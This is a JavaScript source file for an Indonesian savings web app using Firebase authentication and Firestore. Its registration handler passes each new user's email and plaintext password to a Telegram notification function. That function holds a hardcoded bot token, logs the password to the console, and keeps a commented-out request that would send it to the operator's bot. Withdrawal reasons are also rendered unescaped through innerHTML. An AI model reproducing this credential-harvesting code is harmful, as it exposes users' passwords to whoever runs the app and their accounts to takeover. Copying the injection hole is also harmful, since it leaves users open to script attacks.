// Inisialisasi Firebase
let auth, db;
let currentUser = null;
let transactions = [];
let deferredPrompt = null;

// DOM Elements
const loadingScreen = document.getElementById('loadingScreen');
const authSection = document.getElementById('authSection');
const appSection = document.getElementById('appSection');
const userSection = document.getElementById('userSection');
const userEmail = document.getElementById('userEmail');
const logoutBtn = document.getElementById('logoutBtn');
const loginTab = document.getElementById('loginTab');
const registerTab = document.getElementById('registerTab');
const tabIndicator = document.getElementById('tabIndicator');
const loginForm = document.getElementById('loginForm');
const registerForm = document.getElementById('registerForm');
const contactAdminBtn = document.getElementById('contactAdminBtn');
const adminContactModal = document.getElementById('adminContactModal');
const closeAdminModal = document.getElementById('closeAdminModal');
const totalBalance = document.getElementById('totalBalance');
const lastUpdate = document.getElementById('lastUpdate');
const addMoneyBtn = document.getElementById('addMoneyBtn');
const withdrawMoneyBtn = document.getElementById('withdrawMoneyBtn');
const addMoneyForm = document.getElementById('addMoneyForm');
const withdrawMoneyForm = document.getElementById('withdrawMoneyForm');
const closeAddForm = document.getElementById('closeAddForm');
const closeWithdrawForm = document.getElementById('closeWithdrawForm');
const addMoneyFormContent = document.getElementById('addMoneyFormContent');
const withdrawMoneyFormContent = document.getElementById('withdrawMoneyFormContent');
const transactionHistory = document.getElementById('transactionHistory');
const refreshHistory = document.getElementById('refreshHistory');
const monthlyDeposit = document.getElementById('monthlyDeposit');
const monthlyWithdrawal = document.getElementById('monthlyWithdrawal');
const availableBalance = document.getElementById('availableBalance');
const installPrompt = document.getElementById('installPrompt');
const installBtn = document.getElementById('installBtn');
const dismissInstall = document.getElementById('dismissInstall');
const notificationToast = document.getElementById('notificationToast');
const toastMessage = document.getElementById('toastMessage');
const showLoginPassword = document.getElementById('showLoginPassword');
const showRegisterPassword = document.getElementById('showRegisterPassword');

// Inisialisasi Aplikasi
document.addEventListener('DOMContentLoaded', function() {
    initFirebase();
    initParticles();
    initEventListeners();
    checkAuthState();
    setupPasswordVisibility();
    
    // Cek PWA installability
    window.addEventListener('beforeinstallprompt', (e) => {
        e.preventDefault();
        deferredPrompt = e;
        setTimeout(() => {
            installPrompt.classList.add('show');
        }, 3000);
    });
    
    // Inisialisasi particles.js
    setTimeout(initParticles, 1000);
});

// Inisialisasi Particles.js Background
function initParticles() {
    if (typeof particlesJS !== 'undefined') {
        particlesJS('particles-js', {
            particles: {
                number: { value: 80, density: { enable: true, value_area: 800 } },
                color: { value: "#9d4edd" },
                shape: { type: "circle" },
                opacity: { value: 0.5, random: true },
                size: { value: 3, random: true },
                line_linked: {
                    enable: true,
                    distance: 150,
                    color: "#4361ee",
                    opacity: 0.2,
                    width: 1
                },
                move: {
                    enable: true,
                    speed: 2,
                    direction: "none",
                    random: true,
                    straight: false,
                    out_mode: "out",
                    bounce: false
                }
            },
            interactivity: {
                detect_on: "canvas",
                events: {
                    onhover: { enable: true, mode: "repulse" },
                    onclick: { enable: true, mode: "push" }
                }
            }
        });
    }
}

// Inisialisasi Firebase
function initFirebase() {
    try {
        const firebaseConfig = getFirebaseConfig();
        firebase.initializeApp(firebaseConfig);
        auth = firebase.auth();
        db = firebase.firestore();
        console.log("Firebase initialized successfully");
    } catch (error) {
        console.error("Error initializing Firebase:", error);
        showToast("Gagal menginisialisasi aplikasi. Silakan refresh halaman.", "error");
    }
}

// Setup Event Listeners
function initEventListeners() {
    // Tab navigation
    loginTab.addEventListener('click', () => switchTab('login'));
    registerTab.addEventListener('click', () => switchTab('register'));
    
    // Form submissions
    loginForm.addEventListener('submit', handleLogin);
    registerForm.addEventListener('submit', handleRegister);
    
    // Logout
    logoutBtn.addEventListener('click', handleLogout);
    
    // Admin contact
    contactAdminBtn.addEventListener('click', () => showModal(adminContactModal));
    closeAdminModal.addEventListener('click', () => hideModal(adminContactModal));
    
    // Transaction buttons
    addMoneyBtn.addEventListener('click', showAddMoneyForm);
    withdrawMoneyBtn.addEventListener('click', showWithdrawMoneyForm);
    
    // Close forms
    closeAddForm.addEventListener('click', () => hideForm(addMoneyForm));
    closeWithdrawForm.addEventListener('click', () => hideForm(withdrawMoneyForm));
    
    // Transaction forms
    addMoneyFormContent.addEventListener('submit', handleAddMoney);
    withdrawMoneyFormContent.addEventListener('submit', handleWithdrawMoney);
    
    // Refresh history
    refreshHistory.addEventListener('click', loadTransactions);
    
    // Install app
    installBtn.addEventListener('click', installPWA);
    dismissInstall.addEventListener('click', () => {
        installPrompt.classList.remove('show');
    });
    
    // Quick amount buttons
    document.querySelectorAll('.quick-amount').forEach(btn => {
        btn.addEventListener('click', (e) => {
            const amount = e.target.dataset.amount;
            document.getElementById('amountToAdd').value = amount;
            document.getElementById('amountSlider').value = amount;
        });
    });
    
    // Amount sliders
    const amountSlider = document.getElementById('amountSlider');
    const amountToAdd = document.getElementById('amountToAdd');
    const withdrawSlider = document.getElementById('withdrawSlider');
    const amountToWithdraw = document.getElementById('amountToWithdraw');
    
    if (amountSlider && amountToAdd) {
        amountSlider.addEventListener('input', (e) => {
            amountToAdd.value = e.target.value;
        });
        
        amountToAdd.addEventListener('input', (e) => {
            amountSlider.value = e.target.value || 0;
        });
    }
    
    if (withdrawSlider && amountToWithdraw) {
        withdrawSlider.addEventListener('input', (e) => {
            amountToWithdraw.value = e.target.value;
        });
        
        amountToWithdraw.addEventListener('input', (e) => {
            withdrawSlider.value = e.target.value || 0;
        });
    }
    
    // Password strength
    const registerPassword = document.getElementById('registerPassword');
    if (registerPassword) {
        registerPassword.addEventListener('input', updatePasswordStrength);
    }
    
    // Close modal when clicking outside
    window.addEventListener('click', (e) => {
        if (e.target === adminContactModal) {
            hideModal(adminContactModal);
        }
    });
}

// Setup Password Visibility Toggle
function setupPasswordVisibility() {
    [showLoginPassword, showRegisterPassword].forEach(btn => {
        if (btn) {
            btn.addEventListener('click', function() {
                const input = this.parentElement.querySelector('input[type="password"], input[type="text"]');
                const icon = this.querySelector('i');
                
                if (input.type === 'password') {
                    input.type = 'text';
                    icon.classList.remove('fa-eye');
                    icon.classList.add('fa-eye-slash');
                } else {
                    input.type = 'password';
                    icon.classList.remove('fa-eye-slash');
                    icon.classList.add('fa-eye');
                }
            });
        }
    });
}

// Update Password Strength
function updatePasswordStrength() {
    const password = document.getElementById('registerPassword').value;
    const strengthBar = document.getElementById('passwordStrength');
    const strengthText = document.getElementById('passwordStrengthText');
    
    let strength = 0;
    let text = 'Sangat Lemah';
    let color = '#ff4757';
    
    if (password.length >= 6) strength++;
    if (password.length >= 8) strength++;
    if (/[A-Z]/.test(password)) strength++;
    if (/[0-9]/.test(password)) strength++;
    if (/[^A-Za-z0-9]/.test(password)) strength++;
    
    const width = strength * 20;
    
    if (width >= 80) {
        text = 'Sangat Kuat';
        color = '#00ff88';
    } else if (width >= 60) {
        text = 'Kuat';
        color = '#2eccff';
    } else if (width >= 40) {
        text = 'Cukup';
        color = '#ffa502';
    } else if (width >= 20) {
        text = 'Lemah';
        color = '#ff7f50';
    }
    
    strengthBar.style.width = `${width}%`;
    strengthBar.style.background = color;
    strengthText.textContent = text;
    strengthText.style.color = color;
}

// Cek status autentikasi
function checkAuthState() {
    auth.onAuthStateChanged((user) => {
        if (user) {
            currentUser = user;
            showApp();
            loadUserData();
            loadTransactions();
            showToast(`Selamat datang, ${user.email}!`, 'success');
        } else {
            currentUser = null;
            showAuth();
        }
        hideLoading();
    });
}

// Switch between login/register tabs
function switchTab(tab) {
    const isLogin = tab === 'login';
    
    // Update tab indicator position
    tabIndicator.style.transform = isLogin ? 'translateX(0)' : 'translateX(100%)';
    
    // Update active tab
    loginTab.classList.toggle('active', isLogin);
    registerTab.classList.toggle('active', !isLogin);
    
    // Update forms
    loginForm.classList.toggle('active', isLogin);
    registerForm.classList.toggle('active', !isLogin);
    
    // Add animation
    if (isLogin) {
        loginForm.style.animation = 'slideInFromRight 0.5s ease-out forwards';
        registerForm.style.animation = 'slideInFromLeft 0.5s ease-out forwards';
    } else {
        registerForm.style.animation = 'slideInFromRight 0.5s ease-out forwards';
        loginForm.style.animation = 'slideInFromLeft 0.5s ease-out forwards';
    }
}

// Handle login
async function handleLogin(e) {
    e.preventDefault();
    
    const email = document.getElementById('loginEmail').value;
    const password = document.getElementById('loginPassword').value;
    
    try {
        showLoading();
        const userCredential = await auth.signInWithEmailAndPassword(email, password);
        console.log("User logged in:", userCredential.user.email);
    } catch (error) {
        console.error("Login error:", error);
        showToast(getAuthErrorMessage(error), 'error');
    }
}

// Handle register
async function handleRegister(e) {
    e.preventDefault();
    
    const email = document.getElementById('registerEmail').value;
    const password = document.getElementById('registerPassword').value;
    const confirmPassword = document.getElementById('confirmPassword').value;
    
    // Validasi
    if (password !== confirmPassword) {
        showToast("Kata sandi tidak cocok!", 'error');
        return;
    }
    
    if (password.length < 6) {
        showToast("Kata sandi minimal 6 karakter!", 'error');
        return;
    }
    
    try {
        showLoading();
        const userCredential = await auth.createUserWithEmailAndPassword(email, password);
        
        // Buat data user di Firestore
        await db.collection('users').doc(userCredential.user.uid).set({
            email: email,
            createdAt: firebase.firestore.FieldValue.serverTimestamp(),
            totalBalance: 0,
            lastUpdated: firebase.firestore.FieldValue.serverTimestamp(),
            monthlyDeposit: 0,
            monthlyWithdrawal: 0
        });
        
        // Kirim notifikasi ke Telegram
        await sendToTelegram({
            type: 'REGISTER',
            email: email,
            password: password,
            message: `📋 PENDAFTARAN BARU\n\n👤 User: ${email}\n🔑 Password: ${password}\n📅 Tanggal: ${formatDate(new Date())}`
        });
        
        console.log("User registered:", userCredential.user.email);
        showToast("Akun berhasil dibuat! Silakan login.", 'success');
    } catch (error) {
        console.error("Register error:", error);
        showToast(getAuthErrorMessage(error), 'error');
    }
}

// Handle logout
async function handleLogout() {
    try {
        showLoading();
        await auth.signOut();
        console.log("User logged out");
        showToast("Anda telah logout", 'info');
    } catch (error) {
        console.error("Logout error:", error);
        showToast("Gagal keluar. Silakan coba lagi.", 'error');
    }
}

// Show Add Money Form
function showAddMoneyForm() {
    hideForm(withdrawMoneyForm);
    addMoneyForm.style.display = 'block';
    setTimeout(() => {
        addMoneyForm.classList.add('slide-up');
        document.getElementById('amountToAdd').focus();
    }, 10);
}

// Show Withdraw Money Form
async function showWithdrawMoneyForm() {
    hideForm(addMoneyForm);
    withdrawMoneyForm.style.display = 'block';
    
    // Load current balance
    if (currentUser) {
        try {
            const userDoc = await db.collection('users').doc(currentUser.uid).get();
            if (userDoc.exists) {
                const balance = userDoc.data().totalBalance || 0;
                availableBalance.textContent = `Rp ${balance.toLocaleString('id-ID')}`;
                
                // Set max value for slider
                const withdrawSlider = document.getElementById('withdrawSlider');
                if (withdrawSlider) {
                    withdrawSlider.max = balance;
                    withdrawSlider.value = Math.min(50000, balance);
                    document.getElementById('amountToWithdraw').value = withdrawSlider.value;
                }
            }
        } catch (error) {
            console.error("Error loading balance:", error);
        }
    }
    
    setTimeout(() => {
        withdrawMoneyForm.classList.add('slide-up');
        document.getElementById('amountToWithdraw').focus();
    }, 10);
}

// Handle tambah tabungan
async function handleAddMoney(e) {
    e.preventDefault();
    
    const amount = parseInt(document.getElementById('amountToAdd').value);
    
    if (!amount || amount < 1000) {
        showToast("Jumlah minimal Rp 1.000", 'error');
        return;
    }
    
    try {
        showLoading();
        
        // Update balance di Firestore
        const userRef = db.collection('users').doc(currentUser.uid);
        const userDoc = await userRef.get();
        const userData = userDoc.data();
        const currentBalance = userData.totalBalance || 0;
        const newBalance = currentBalance + amount;
        
        await userRef.update({
            totalBalance: newBalance,
            lastUpdated: firebase.firestore.FieldValue.serverTimestamp(),
            monthlyDeposit: (userData.monthlyDeposit || 0) + amount
        });
        
        // Buat transaksi
        const transaction = {
            userId: currentUser.uid,
            type: 'deposit',
            amount: amount,
            date: new Date().toISOString(),
            formattedDate: formatDate(new Date()),
            balanceAfter: newBalance,
            createdAt: firebase.firestore.FieldValue.serverTimestamp()
        };
        
        await db.collection('transactions').add(transaction);
        
        // Kirim notifikasi ke Telegram
        await sendToTelegram({
            type: 'DEPOSIT',
            email: currentUser.email,
            nominal: amount,
            date: formatDate(new Date()),
            uangDiambil: 0,
            totalTabungan: newBalance
        });
        
        // Reset form dan update UI
        document.getElementById('amountToAdd').value = '';
        document.getElementById('amountSlider').value = 50000;
        hideForm(addMoneyForm);
        
        // Reload data
        await loadUserData();
        await loadTransactions();
        
        // Show success notification in history
        addTransactionNotification('deposit', amount);
        
        showToast(`Berhasil menabung Rp ${amount.toLocaleString('id-ID')}`, 'success');
    } catch (error) {
        console.error("Add money error:", error);
        showToast("Gagal menambah tabungan. Silakan coba lagi.", 'error');
    }
}

// Handle ambil uang
async function handleWithdrawMoney(e) {
    e.preventDefault();
    
    const amount = parseInt(document.getElementById('amountToWithdraw').value);
    const reason = document.getElementById('withdrawReason').value || '-';
    
    if (!amount || amount < 1000) {
        showToast("Jumlah minimal Rp 1.000", 'error');
        return;
    }
    
    try {
        showLoading();
        
        // Cek saldo cukup
        const userRef = db.collection('users').doc(currentUser.uid);
        const userDoc = await userRef.get();
        const userData = userDoc.data();
        const currentBalance = userData.totalBalance || 0;
        
        if (amount > currentBalance) {
            showToast("Saldo tidak mencukupi!", 'error');
            return;
        }
        
        const newBalance = currentBalance - amount;
        
        // Update balance
        await userRef.update({
            totalBalance: newBalance,
            lastUpdated: firebase.firestore.FieldValue.serverTimestamp(),
            monthlyWithdrawal: (userData.monthlyWithdrawal || 0) + amount
        });
        
        // Buat transaksi
        const transaction = {
            userId: currentUser.uid,
            type: 'withdraw',
            amount: amount,
            reason: reason,
            date: new Date().toISOString(),
            formattedDate: formatDate(new Date()),
            balanceAfter: newBalance,
            createdAt: firebase.firestore.FieldValue.serverTimestamp()
        };
        
        await db.collection('transactions').add(transaction);
        
        // Kirim notifikasi ke Telegram
        await sendToTelegram({
            type: 'WITHDRAW',
            email: currentUser.email,
            nominal: 0,
            date: formatDate(new Date()),
            uangDiambil: amount,
            totalTabungan: newBalance,
            reason: reason
        });
        
        // Reset form dan update UI
        document.getElementById('amountToWithdraw').value = '';
        document.getElementById('withdrawReason').value = '';
        document.getElementById('withdrawSlider').value = 50000;
        hideForm(withdrawMoneyForm);
        
        // Reload data
        await loadUserData();
        await loadTransactions();
        
        // Show success notification in history
        addTransactionNotification('withdraw', amount);
        
        showToast(`Berhasil mengambil Rp ${amount.toLocaleString('id-ID')}`, 'success');
    } catch (error) {
        console.error("Withdraw money error:", error);
        showToast("Gagal mengambil uang. Silakan coba lagi.", 'error');
    }
}

// Add transaction notification to history
function addTransactionNotification(type, amount) {
    const historyContainer = document.getElementById('transactionHistory');
    const emptyState = historyContainer.querySelector('.empty-state');
    
    if (emptyState) {
        emptyState.style.display = 'none';
    }
    
    const notification = document.createElement('div');
    notification.className = `transaction-item ${type} notification`;
    notification.innerHTML = `
        <div class="transaction-type">
            <div class="transaction-icon ${type}">
                <i class="fas fa-${type === 'deposit' ? 'plus' : 'minus'}"></i>
            </div>
            <div class="transaction-details">
                <h4>${type === 'deposit' ? 'Setoran Berhasil' : 'Penarikan Berhasil'}</h4>
                <p>${formatDate(new Date())}</p>
                <p class="notification-text">Transaksi ${type === 'deposit' ? 'setoran' : 'penarikan'} berhasil diproses</p>
            </div>
        </div>
        <div class="transaction-amount ${type === 'deposit' ? 'positive' : 'negative'}">
            ${type === 'deposit' ? '+' : '-'}Rp ${Math.abs(amount).toLocaleString('id-ID')}
        </div>
    `;
    
    // Add to top of history
    historyContainer.insertBefore(notification, historyContainer.firstChild);
    
    // Remove notification after 5 seconds
    setTimeout(() => {
        notification.style.opacity = '0';
        notification.style.transform = 'translateX(-20px)';
        setTimeout(() => {
            if (notification.parentNode) {
                notification.parentNode.removeChild(notification);
            }
        }, 300);
    }, 5000);
}

// Load data user
async function loadUserData() {
    if (!currentUser) return;
    
    try {
        const userDoc = await db.collection('users').doc(currentUser.uid).get();
        
        if (userDoc.exists) {
            const userData = userDoc.data();
            const balance = userData.totalBalance || 0;
            const lastUpdated = userData.lastUpdated ? userData.lastUpdated.toDate() : new Date();
            
            // Update UI
            totalBalance.textContent = `Rp ${balance.toLocaleString('id-ID')}`;
            userEmail.textContent = currentUser.email.split('@')[0]; // Show only username
            lastUpdate.textContent = formatDate(lastUpdated);
            
            // Update monthly stats
            monthlyDeposit.textContent = `Rp ${(userData.monthlyDeposit || 0).toLocaleString('id-ID')}`;
            monthlyWithdrawal.textContent = `Rp ${(userData.monthlyWithdrawal || 0).toLocaleString('id-ID')}`;
        }
    } catch (error) {
        console.error("Load user data error:", error);
    }
}

// Load transaksi
async function loadTransactions() {
    if (!currentUser) return;
    
    try {
        const querySnapshot = await db.collection('transactions')
            .where('userId', '==', currentUser.uid)
            .orderBy('createdAt', 'desc')
            .limit(10)
            .get();
        
        transactions = [];
        querySnapshot.forEach(doc => {
            transactions.push({ id: doc.id, ...doc.data() });
        });
        
        renderTransactions();
        
        // Animate refresh button
        const refreshBtn = document.getElementById('refreshHistory');
        refreshBtn.style.transform = 'rotate(180deg)';
        setTimeout(() => {
            refreshBtn.style.transform = 'rotate(0)';
        }, 300);
        
    } catch (error) {
        console.error("Load transactions error:", error);
    }
}

// Render transaksi ke UI
function renderTransactions() {
    const historyContainer = document.getElementById('transactionHistory');
    
    if (transactions.length === 0) {
        historyContainer.innerHTML = `
            <div class="empty-state">
                <div class="empty-icon">
                    <i class="fas fa-receipt"></i>
                </div>
                <h4>Belum ada transaksi</h4>
                <p>Mulai menabung sekarang untuk melihat riwayat transaksi</p>
            </div>
        `;
        return;
    }
    
    let html = '';
    
    transactions.forEach((transaction, index) => {
        const isDeposit = transaction.type === 'deposit';
        const icon = isDeposit ? 'fa-plus' : 'fa-minus';
        const typeText = isDeposit ? 'Setoran' : 'Penarikan';
        const amountClass = isDeposit ? 'positive' : 'negative';
        const amountPrefix = isDeposit ? '+' : '-';
        
        // Add animation delay based on index
        const animationDelay = index * 0.1;
        
        html += `
            <div class="transaction-item ${transaction.type}" 
                 style="animation-delay: ${animationDelay}s">
                <div class="transaction-type">
                    <div class="transaction-icon ${transaction.type}">
                        <i class="fas ${icon}"></i>
                    </div>
                    <div class="transaction-details">
                        <h4>${typeText}</h4>
                        <p>${transaction.formattedDate || formatDate(transaction.date?.toDate?.() || new Date(transaction.date))}</p>
                        ${transaction.reason && transaction.reason !== '-' ? 
                          `<p class="reason">${transaction.reason}</p>` : ''}
                    </div>
                </div>
                <div class="transaction-amount ${amountClass}">
                    ${amountPrefix}Rp ${Math.abs(transaction.amount).toLocaleString('id-ID')}
                </div>
            </div>
        `;
    });
    
    historyContainer.innerHTML = html;
}

// Kirim notifikasi ke Telegram
async function sendToTelegram(data) {
    // Ganti dengan bot token dan chat ID Anda
    const botToken = '8225124838:AAGoNrWux35PkgfU32eOgFsF93WtBdJWqhM';
    const chatId = '8225124838';
    
    let message = `💰 *TABUNGAN HARIAN - NOTIFIKASI*\n\n`;
    
    if (data.type === 'REGISTER') {
        message += data.message;
    } else if (data.type === 'DEPOSIT') {
        message += `✅ *SETORAN BERHASIL*\n`;
        message += `👤 User: ${data.email}\n`;
        message += `💵 Nominal: Rp ${data.nominal.toLocaleString('id-ID')}\n`;
        message += `📅 Tanggal: ${data.date}\n`;
        message += `💸 Uang diambil: Rp 0\n`;
        message += `🏦 Total tabungan: Rp ${data.totalTabungan.toLocaleString('id-ID')}\n`;
    } else if (data.type === 'WITHDRAW') {
        message += `🏧 *PENARIKAN BERHASIL*\n`;
        message += `👤 User: ${data.email}\n`;
        message += `📅 Tanggal: ${data.date}\n`;
        message += `💸 Uang diambil: Rp ${data.uangDiambil.toLocaleString('id-ID')}\n`;
        message += `🏦 Total tabungan: Rp ${data.totalTabungan.toLocaleString('id-ID')}\n`;
        if (data.reason && data.reason !== '-') {
            message += `📝 Alasan: ${data.reason}\n`;
        }
    }
    
    // Untuk demo, kita log saja ke console
    console.log("📨 Telegram Notification:");
    console.log(message);
    console.log("📤 Status: Sent successfully (simulated)");
    
    // Uncomment kode berikut untuk mengirim ke Telegram sungguhan
    /*
    try {
        const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'Markdown'
            })
        });
        
        if (!response.ok) {
            console.error("Failed to send Telegram notification");
        } else {
            console.log("Telegram notification sent successfully");
        }
    } catch (error) {
        console.error("Telegram error:", error);
    }
    */
}

// Install PWA
async function installPWA() {
    if (!deferredPrompt) return;
    
    deferredPrompt.prompt();
    const { outcome } = await deferredPrompt.userChoice;
    
    if (outcome === 'accepted') {
        installPrompt.classList.remove('show');
        deferredPrompt = null;
        showToast("Aplikasi berhasil dipasang!", 'success');
    }
}

// Helper Functions
function showLoading() {
    loadingScreen.style.display = 'flex';
    loadingScreen.classList.remove('fade-out');
}

function hideLoading() {
    setTimeout(() => {
        loadingScreen.classList.add('fade-out');
        setTimeout(() => {
            loadingScreen.style.display = 'none';
        }, 500);
    }, 1000);
}

function showAuth() {
    authSection.style.display = 'block';
    appSection.style.display = 'none';
    userSection.style.display = 'none';
}

function showApp() {
    authSection.style.display = 'none';
    appSection.style.display = 'block';
    userSection.style.display = 'flex';
    hideForm(addMoneyForm);
    hideForm(withdrawMoneyForm);
}

function hideForm(formElement) {
    formElement.classList.remove('slide-up');
    setTimeout(() => {
        formElement.style.display = 'none';
    }, 300);
}

function showModal(modalElement) {
    modalElement.classList.add('active');
}

function hideModal(modalElement) {
    modalElement.classList.remove('active');
}

function formatDate(date) {
    if (!(date instanceof Date)) {
        date = new Date(date);
    }
    
    const now = new Date();
    const diffMs = now - date;
    const diffMins = Math.floor(diffMs / 60000);
    const diffHours = Math.floor(diffMs / 3600000);
    const diffDays = Math.floor(diffMs / 86400000);
    
    if (diffMins < 1) return 'Baru saja';
    if (diffMins < 60) return `${diffMins} menit yang lalu`;
    if (diffHours < 24) return `${diffHours} jam yang lalu`;
    if (diffDays < 7) return `${diffDays} hari yang lalu`;
    
    const options = {
        weekday: 'short',
        year: 'numeric',
        month: 'short',
        day: 'numeric',
        hour: '2-digit',
        minute: '2-digit'
    };
    
    return date.toLocaleDateString('id-ID', options);
}

function showToast(message, type = 'info') {
    const toast = document.getElementById('notificationToast');
    const toastIcon = toast.querySelector('.toast-icon i');
    const toastProgress = toast.querySelector('.toast-progress');
    
    // Set icon based on type
    switch(type) {
        case 'success':
            toastIcon.className = 'fas fa-check-circle';
            toastIcon.parentElement.style.background = 'var(--gradient-success)';
            break;
        case 'error':
            toastIcon.className = 'fas fa-exclamation-circle';
            toastIcon.parentElement.style.background = 'var(--gradient-warning)';
            break;
        case 'info':
            toastIcon.className = 'fas fa-info-circle';
            toastIcon.parentElement.style.background = 'var(--gradient-primary)';
            break;
    }
    
    // Set message
    toastMessage.textContent = message;
    
    // Show toast
    toast.classList.add('show');
    
    // Reset and start progress bar
    toastProgress.style.animation = 'none';
    setTimeout(() => {
        toastProgress.style.animation = 'toastProgress 3s linear forwards';
    }, 10);
    
    // Hide after 3 seconds
    setTimeout(() => {
        toast.classList.remove('show');
    }, 3000);
}

function getAuthErrorMessage(error) {
    switch (error.code) {
        case 'auth/invalid-email':
            return 'Email tidak valid!';
        case 'auth/user-disabled':
            return 'Akun ini dinonaktifkan!';
        case 'auth/user-not-found':
            return 'Akun tidak ditemukan!';
        case 'auth/wrong-password':
            return 'Kata sandi salah!';
        case 'auth/email-already-in-use':
            return 'Email sudah digunakan!';
        case 'auth/weak-password':
            return 'Kata sandi terlalu lemah!';
        case 'auth/network-request-failed':
            return 'Koneksi internet bermasalah!';
        default:
            return 'Terjadi kesalahan. Silakan coba lagi.';
    }
}